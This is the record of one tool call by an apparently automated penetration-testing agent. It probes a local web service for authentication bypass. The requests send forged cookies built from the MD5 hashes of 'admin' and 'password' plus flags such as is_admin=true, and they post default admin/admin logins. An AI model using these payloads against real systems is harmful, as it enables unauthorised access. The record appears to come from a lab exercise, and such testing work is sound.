# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"admin_md5_cookies","params":{"fuzztag":true,"max-body-size":200,"max-requests":12,"packet":"GET /admin/ HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nCookie: {{params(c)}}\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"c":["auth=21232f297a57a5a743894a0e4a801fc3","token=21232f297a57a5a743894a0e4a801fc3","session=21232f297a57a5a743894a0e4a801fc3","user=21232f297a57a5a743894a0e4a801fc3","admin=21232f297a57a5a743894a0e4a801fc3","auth=5f4dcc3b5aa765d61d8327deb882cf99","token=5f4dcc3b5aa765d61d8327deb882cf99","admin=1; auth=1; role=admin","authenticated=true","logged_in=true","is_admin=true; user=admin","PHPSESSID=21232f297a57a5a743894a0e4a801fc3"]}},"reason":"测试 /admin/ 是否接受硬编码 hash/token Cookie","tool_name":"do_http_request"},{"identifier":"home_post_login","params":{"fuzztag":true,"max-body-size":300,"max-requests":4,"packet":"POST /home.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{params(l)}}\r\nConnection: close\r\n\r\n{{params(b)}}","redirect-times":0,"timeout":10,"variables":{"b":["username=admin\u0026password=admin","username=admin\u0026password=x","login=1\u0026username=admin\u0026password=admin"],"l":["29","25","37"]}},"reason":"测试 home.php 是否也处理登录 POST","tool_name":"do_http_request"},{"identifier":"admin_post","params":{"fuzztag":true,"max-body-size":300,"max-requests":4,"packet":"POST /admin/ HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{params(l)}}\r\nConnection: close\r\n\r\n{{params(b)}}","redirect-times":0,"timeout":10,"variables":{"b":["username=admin\u0026password=admin","admin=1"],"l":["29","7"]}},"reason":"测试 /admin/ 是否通过 POST 验证","tool_name":"do_http_request"}],"identifier":"final_auth_probes"}
```

